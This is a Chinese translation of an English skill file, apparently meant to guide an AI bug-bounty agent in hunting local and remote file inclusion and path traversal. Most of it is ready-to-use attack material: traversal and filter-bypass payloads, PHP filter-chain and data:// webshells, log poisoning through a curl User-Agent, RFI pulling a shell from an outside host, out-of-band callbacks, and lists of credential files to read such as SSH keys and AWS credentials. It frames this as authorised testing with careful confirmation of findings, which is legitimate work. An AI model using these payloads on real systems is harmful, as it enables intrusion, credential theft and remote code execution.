---
name: hunt-lfi
description: "Hunt Local File Inclusion (LFI), Remote File Inclusion (RFI), and Path Traversal — /etc/passwd read, log poisoning → RCE, PHP filter-chain RCE (no upload needed), php:// / data:// / zip:// / phar:// wrappers, RFI via allow_url_include, directory traversal read/write/delete. Covers OOB/blind LFI confirmation and false-positive discipline. Use when hunting file-include or path-traversal bugs on any target."
sources: hackerone_public, synacktiv_research, portswigger_research
report_count: 24
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-lfi/SKILL.md](../../../../skills/hunt-lfi/SKILL.md)

# HUNT-LFI：本地 / 远程文件包含与路径遍历

## 高价值目标

能够达成代码执行的 LFI 为严重级别。纯粹的任意文件读取在泄露敏感信息（`.env`、`wp-config.php`、私钥、云凭据）时为高危，仅能读取非敏感文件时为中危。

**价值最高的利用链（按 2026 年的可靠性大致排序）：**

- **PHP filter-chain → RCE**：现代默认路径。通过串联 `iconv` 转换在内存中伪造任意 PHP payload，可将单纯的 `php://filter` *文件读取*原语升级为 RCE，**无需上传端点，也无需可写文件**（Synacktiv，2022）。见下方专节。这是最值得尝试、也最容易被遗漏的一项。
- **日志投毒 → RCE**：向 Apache/Nginx 日志（User-Agent / URL 路径）注入 PHP，然后包含该日志。这种做法越来越受 `open_basedir` 和日志权限限制，因此先核实日志*可读*。
- **PHP 包装器 → 源码泄露**：`php://filter/convert.base64-encode/resource=index.php` 会泄露源码；通过读源码寻找更多 LFI sink、密钥以及包含基础路径。
- **RFI → RCE**：当 `allow_url_include=On` 时，`?file=http://OOB/shell.txt` 会拉取并执行远程代码。现代配置中较少见，但一旦存在就是轻而易举的严重漏洞。
- **phar:// 反序列化**：构造的 PHAR 加上任意会在元数据上触发反序列化的 sink → 对象注入 RCE。
- **zip:// / data:// 利用链**以及**会话/上传投毒**，用于包装器被拦截的情形。

---

## OOB / 盲打 LFI 确认闸门（先读这一节）

LFI 常常是**盲打**：被包含的内容会被解析/执行，但从不反射，或者页面把文件吞进你无法看到的模板里。**不要**仅凭间接信号就声称存在 LFI。

### 什么不算确认

- `../../etc/passwd` 与普通值返回不同的状态码或错误字符串。应用可能只是在匹配 `../` 字符串，返回固定的 403/500，根本没有触碰文件系统。
- 你的输入**被回显**在错误消息里（例如 `failed to open '/var/www/../../etc/passwd'`）。那只是路径*格式化器*，不能证明文件被读取。真实的读取展示的是文件**内容**，而不是你的路径。
- 一个“看起来不一样”的页面。输入反射或 WAF 拦截页产生的差异与真实读取无关。

### 什么算确认

- **直接读取：** 出现实际的文件*内容*（真实的 `root:x:0:0:` 行，或在将 filter 输出 base64 解码后看到真实的 PHP 源码）。
- **通过 OOB 外带实现盲读：** 使用 php://filter 或 XXE 风格的利用链，其 payload 向你的 **Burp Collaborator** 子域发起 DNS/HTTP 回调，或使用触发外连请求的 `expect://` / 包装器。针对某 sink 唯一的 Collaborator 命中（DNS + HTTP，并带服务器源 IP）证明包含确实执行了。
- **通过差分/时序实现盲读：** 包含一个你*知道*存在且较大的文件（`/etc/passwd`）与一个不存在的文件（`/etc/passwd_nope_<rand>`）进行对比。稳定、可重复的响应长度或延迟差异 = 真实的文件系统访问。再用第三个已知存在的路径确认，以排除巧合。

### 默认工作流

1. 选择一个**唯一标记**目标：优先选择内容可精确指纹识别的文件（`/etc/passwd` → grep `^root:`）。对于盲打，使用 php://filter base64 读取并解码；不完整或被截断的 base64 仍能解码出可识别的源码。
2. 为每个 sink 生成带子标签的 Collaborator payload（`lfi-page.<collab>`、`lfi-tpl.<collab>`），让回调能识别是哪个参数触发的。
3. 发送，等待 30–120s，轮询 OOB。
4. **只有**在出现内容匹配、Collaborator 回调，或经三重确认稳定的时序/长度差异之后，才声称 LFI。回显的路径和单纯的状态码变化应撤回。

---

## 攻击面信号

### URL / 请求体参数

```
?page=  ?file=  ?path=  ?template=  ?view=  ?lang=  ?module=
?include=  ?doc=  ?load=  ?read=  ?content=  ?theme=  ?layout=
?component=  ?download=  ?img=  ?pdf=  ?report=  ?style=  ?dir=
JSON bodies: {"filename":...} {"template":...} {"path":...}
```

### 技术栈信号

| 信号                                                  | 载体                                                    |
| ----------------------------------------------------- | ------------------------------------------------------- |
| PHP（`X-Powered-By`、`.php`、PHPSESSID）              | php:// filter-chain RCE、phar://、zip://、data://       |
| Apache/Nginx 日志可读                                 | 日志投毒 → RCE（先核实可读性）                          |
| Apache 2.4.49 / 2.4.50（`Server:` banner）            | CVE-2021-41773 / CVE-2021-42013 遍历 → RCE              |
| Windows 上的 PHP-CGI（XAMPP、`php-cgi.exe`）          | CVE-2024-4577 参数注入 → RCE                            |
| Java servlet（`/WEB-INF/`）                           | `WEB-INF/web.xml`、`classes/`、`application.properties` |
| Python Flask/Django                                   | `/proc/self/environ`、`settings.py`、`SECRET_KEY`       |
| Node.js file-serve / `res.sendFile`、`express.static` | 路径遍历读取、`require()` 遍历                          |
| Windows IIS / .NET                                    | `..\..\web.config`、`C:\Windows\win.ini`、machineKey    |

---

## 逐步方法论

### Phase 1：识别候选

```bash
cat recon/$TARGET/urls.txt | gf lfi > recon/$TARGET/lfi-candidates.txt
grep -E "(\?|&)(page|file|path|template|view|lang|module|include|doc|load|read|content|download|img|pdf|report|dir)=" \
  recon/$TARGET/urls.txt
ffuf -u "https://$TARGET/FUZZ" -w ~/wordlists/lfi-paths.txt -mc 200,301,302
```

### Phase 2：路径遍历（读取）

```bash
?file=../../../etc/passwd
?file=....//....//....//etc/passwd            # ../ stripping once → ....// survives
?file=..%2f..%2f..%2fetc%2fpasswd             # single URL-encode
?file=..%252f..%252f..%252fetc%252fpasswd     # double encode (decoded twice server-side)
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd          # encode dots too
?file=/etc/passwd%00.png                      # null byte — PHP < 5.3.4 only
?file=....\/....\/etc\/passwd                  # mixed slash
# Prefix-forced base (app prepends /var/www/): pad with extra ../, or absolute path if no prefix
# UTF-8 overlong: %c0%ae%c0%ae%2f  (legacy servers)
```

```bash
# Windows
?file=..\..\..\windows\win.ini
?file=..%5c..%5c..%5cwindows%5cwin.ini
?file=C:\inetpub\wwwroot\web.config
```

### Phase 3：PHP 包装器（源码泄露）

```bash
?file=php://filter/convert.base64-encode/resource=index.php   # decode base64 → source
?file=php://filter/read=string.rot13/resource=config.php
?file=php://filter/convert.base64-encode/resource=../app/Config.php
# Always base64-encode source reads: raw <?php ... ?> is parsed/swallowed and you see nothing.
```

### Phase 4：PHP filter-chain → RCE（无需上传，无需可写文件）

现代旗舰技术（Synacktiv，2022）。如果你有一个支持 `php://` 且能*读取*文件的 LFI，你也能*执行*攻击者选择的 PHP。`iconv` 字符集转换在 `php://filter` 内串联，输出受控字节并前置到资源之前，直到伪造出完整的 `<?php ... ?>` payload，随后 `include()` 会执行它。**不需要上传端点，不需要日志访问，也不需要可写路径。**

```bash
# Generate the chain (public tool, no CVE — it abuses documented iconv behaviour):
#   git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# Tool prints a long php://filter|convert.iconv.*|...|resource=php://temp string.
# Drop it into the sink:
?file=php://filter/convert.iconv.UTF8.CSISO2022KR|...<long-chain>...|convert.base64-decode/resource=php://temp&c=id
```

注意事项 / 坑：

- 要求包含 sink 接受 `php://filter` scheme（大多数调用 `include`/`require`/`file_get_contents` 处理参数的 LFI sink 都满足）。
- Payload 会变得**很长**（10–50KB）。如果参数有长度限制或因体积被 WAF 拦截，就把它移到 POST body，或使用极简 payload（`<?=`简写`?>`）。
- 对于盲打目标，将利用链 payload 设为 Collaborator 回调（`<?php file_get_contents("http://x.<collab>/".`id`);?>`）以通过 OOB 确认执行。
- 即使日志投毒失败（日志不可读、`open_basedir`），此方法仍然有效。只要你拥有 php:// filter 读取，就应尝试它。

### Phase 5：代码执行包装器（配置前提）

```bash
# data:// — executes inline; REQUIRES allow_url_include=On
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id   # <?php system($_GET['c']);?>

# php://input — body is treated as the included resource; ALSO REQUIRES allow_url_include=On
#   POST ?file=php://input    body: <?php system($_GET['c']); ?>
#   (Same prerequisite as data://. Do NOT assume this works on default PHP config.)

# expect:// — direct command exec; requires the (rare) expect extension loaded
?file=expect://id
```

### Phase 6：远程文件包含（RFI）

RFI 指包含目标是**远程 URL**。前提条件：`allow_url_include=On`（以及 `allow_url_fopen=On`）。现代 PHP 默认关闭，但在遗留或配置错误的主机上仍可见。

```bash
# Host a payload you control, then:
?file=http://OOB-HOST/shell.txt          # shell.txt contains <?php system($_GET['c']); ?>
?file=https://OOB-HOST/shell.txt?
?file=ftp://OOB-HOST/shell.txt
# Detection without RCE: point at a Burp Collaborator HTTP URL. A callback (server IP) = the
# include fetched remotely → RFI confirmed even if execution is blocked. No callback = not RFI.
# Bypass appended extension (?file=$x.".php"): trailing ? or # to truncate, or ?file=http://OOB/shell
```

### Phase 7：日志投毒 → RCE

```bash
# Step 1: inject PHP into a log the include can read
curl -s "https://$TARGET/" -H "User-Agent: <?php system(\$_GET['c']); ?>"
# Step 2: include it (verify the log is readable first — read it plain before poisoning)
?file=../../../var/log/apache2/access.log&c=id
?file=../../../var/log/nginx/access.log&c=id
?file=/proc/self/fd/0&c=id                  # stdin fd (varies)
# Candidate logs: /var/log/apache2/access.log /var/log/httpd/access_log
#   /var/log/nginx/access.log /var/log/auth.log (SSH user poisoning) /proc/self/environ
```

### Phase 8：会话 / 上传投毒

```bash
# PHP session: set payload in a stored field (username/profile), then include the session file
?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id
?file=/tmp/sess_<PHPSESSID>&c=id
# phar:// object injection (needs an unserialize-on-metadata sink + any file upload):
?file=phar:///var/www/uploads/evil.jpg     # JPEG magic bytes prepended to a PHAR
# zip:// — archive containing the target, or a symlink to /etc/passwd
?file=zip:///var/www/uploads/a.zip%23path/inside.txt
```

### Phase 8b：归档解压与图像处理 sink（不需要 `?file=`）

两类不属于查询参数文件读取的 LFI/遍历攻击面：

- **Zip Slip / tar 符号链接逃逸**：服务器解压用户提供的 tar/zip 时，会遵循 `../../` 形式的条目名或内嵌符号链接（tar 会保留符号链接），从而在解压目录之外读写。构造名为 `../../../etc/cron.d/x` 的归档条目，或指向 `/etc/passwd` 的符号链接；通过在上传目录之外写入唯一 canary 来确认。已公开披露：reports/1439593、reports/733072、reports/822262。
- **ImageMagick coder 读取 sink**：图像转换/缩略图/头像功能即使没有文件参数，也能通过 MSL/MVG coder 读取本地文件：文件名/标签 `label:@/etc/passwd`，或 MSL payload（`<image xlink:href="msl:/etc/passwd">`）配合 `msl:`/`ephemeral:` 伪协议（ImageTragick CVE-2016-3714 家族）。已公开披露：reports/1858574。与 `hunt-file-upload` 配合使用。

### Phase 9：自动化（随后所有结果都手动确认）

```bash
ffuf -u "https://$TARGET/page.php?file=FUZZ" -w ~/wordlists/lfi.txt -mc all -fr "not found"
wfuzz -c -z file,/usr/share/wfuzz/wordlist/vulns/lfi.txt --hh <baseline-len> \
  "https://$TARGET/page.php?file=FUZZ"
dotdotpwn -m http -h $TARGET -o unix
# Burp: Intruder over the bypass table; Collaborator for blind/RFI confirmation.
```

---

## 具名 CVE / 公开技术（依据）

针对上述模式，以下为经过验证且归属正确的引用：

- **PHP filter-chain 到 RCE**：Synacktiv 研究（2022）；`php_filter_chain_generator`。并非 CVE，而是对已公开文档化的 `iconv` 行为的滥用。这是单纯的任意文件读取会被升级为严重级别的理由。
- **CVE-2021-41773**：Apache HTTP Server 2.4.49 路径遍历（规范化路径中的 `%2e`）→ 文件读取，开启 `mod_cgi` 时可 RCE。
- **CVE-2021-42013**：Apache HTTP Server 2.4.50 对上述问题的修复不完整（双重编码 `%%32%65`）→ 遍历/RCE。
- **CVE-2024-4577**：Windows 上的 PHP-CGI 参数注入（Best-Fit 编码）；可在 XAMPP 风格的技术栈上触发，从文件服务一路串联到 RCE。

> 依据说明：本技能基于 31 份已公开披露的 LFI/路径遍历报告构建。在 write-up 中引用某个具体的 HackerOne 报告时，请链接你实际使用的报告 URL/ID，**不要**凭记忆转述报告 ID。错误的 ID 比没有更糟。

---

## 值得读取的敏感文件

```
# Linux
/etc/passwd  /etc/hosts  /etc/shadow (rarely readable)
/proc/self/environ  /proc/self/cmdline  /proc/self/status
/var/www/html/.env  /var/www/html/config.php  /var/www/html/wp-config.php
/home/*/.ssh/id_rsa  /root/.ssh/id_rsa  /root/.bash_history
/var/www/html/app/config/parameters.yml   # Symfony
.git/config  .git/HEAD  composer.json  package.json
# App / cloud secrets
/proc/self/environ  ~/.aws/credentials  ~/.docker/config.json  /run/secrets/*
# Windows / .NET
C:\Windows\win.ini  C:\inetpub\wwwroot\web.config  ..\..\web.config
C:\Windows\System32\inetsrv\config\applicationHost.config
```

---

## 绕过对照表

| 过滤器                   | 绕过方式                                                  |
| ------------------------ | --------------------------------------------------------- |
| 移除一次 `../`           | `....//` 或 `..../\`（移除后重新拼出 `../`）              |
| 只做一次 URL 解码        | `%252f`（双重编码 `/`），点号用 `%252e`                   |
| 只解码一次并拦截 `..`    | 编码点号：`%2e%2e%2f` / 超长编码 `%c0%ae`（旧服务器）     |
| 给输入追加 `.php`        | 用 `?` 或 `#` 截断；空字节 `%00`（PHP < 5.3.4）           |
| 拦截 `php://` scheme     | 尝试 `PHP://`、`pHp://`，或 `data://` / `expect://`       |
| 前置固定基础目录         | 使用足够多的 `../` 逃逸；若没有前置基础路径则使用绝对路径 |
| 拦截字面量 `/etc/passwd` | 路径截断、`/etc/./passwd`、`/etc//passwd`                 |
| WAF 拦截长 filter-chain  | 将链移到 POST body / 最小化 payload                       |
| Windows                  | `..\..\..\windows\win.ini`、`..%5c..%5c`                  |

---

## 利用链表

| LFI 原语            | 链接到                                     | 影响                                 |
| ------------------- | ------------------------------------------ | ------------------------------------ |
| `php://filter` 读取 | **filter-chain RCE（Phase 4）**            | 无需上传的 RCE：**严重**             |
| 文件读取            | `.env` / `config.php` / `wp-config.php`    | 数据库凭据、API 密钥 → 后端接管      |
| 文件读取            | `/proc/self/environ`、`~/.aws/credentials` | 环境密钥、云密钥 → SSRF/IAM 横向移动 |
| 远程 URL 包含       | RFI（`allow_url_include`）                 | 直接 RCE：**严重**                   |
| 文件读取 + 上传     | phar:// / 日志 / 会话投毒                  | RCE：**严重**                        |
| 源码泄露            | 完整应用源码                               | 硬编码密钥、新的 sink、machineKey    |

---

## 验证规范

**直接读取证明（不是误报）：**

- 展示真实的*内容*，而不是回显的路径。`/etc/passwd` 必须包含字面的 `root:x:0:0:root:/root:` 行。将响应与一个已知正常的参数值做 diff，差异必须是文件正文，而不是 WAF/错误页。
- 对于源码读取，**base64 必须能解码为合法 PHP**。解码出乱码/空内容 = 没有真实读取。
- 排除反射：确认标记文本不只是你的输入被原样弹回。请求 `/etc/passwd` 和 `/etc/passwd_<rand>`（不存在），只有真实文件会返回内容。

**盲打 / OOB 证明：**

- 没有反射？使用回调到**唯一 Burp Collaborator 子域**的 php://filter-chain 或 RFI payload。在声称包含已执行之前，必须收到带服务器源 IP 的 DNS + HTTP 命中。为每个 sink 设子标签。
- 时序/长度盲打：三重确认稳定差异（已知大文件 vs 不存在文件 vs 第二个已知文件）。一次性差异是噪声，应撤回。

**部分 / 截断读取：**

- 模板处理可能对文件做 HTML 转义或截断。使用 `php://filter/convert.base64-encode`，即使读取被截断也能解码出可识别的字节；报告你实际恢复的内容，而不是你以为存在的内容。

**RCE 证明：** 展示你控制的命令输出：反射的 `id` / `whoami` / `hostname`，或来自已执行 payload 内部的 OOB 回调（`curl http://<collab>/`）。“payload 被接受了”并不等于 RCE。

**严重性：**

- 非敏感文件读取：**中危**
- 泄露数据库凭据 / API 密钥 / 私钥 / 云凭据的文件读取：**高危**
- 通过 filter-chain / RFI / 日志 / 会话 / phar / CVE 的 RCE：**严重**
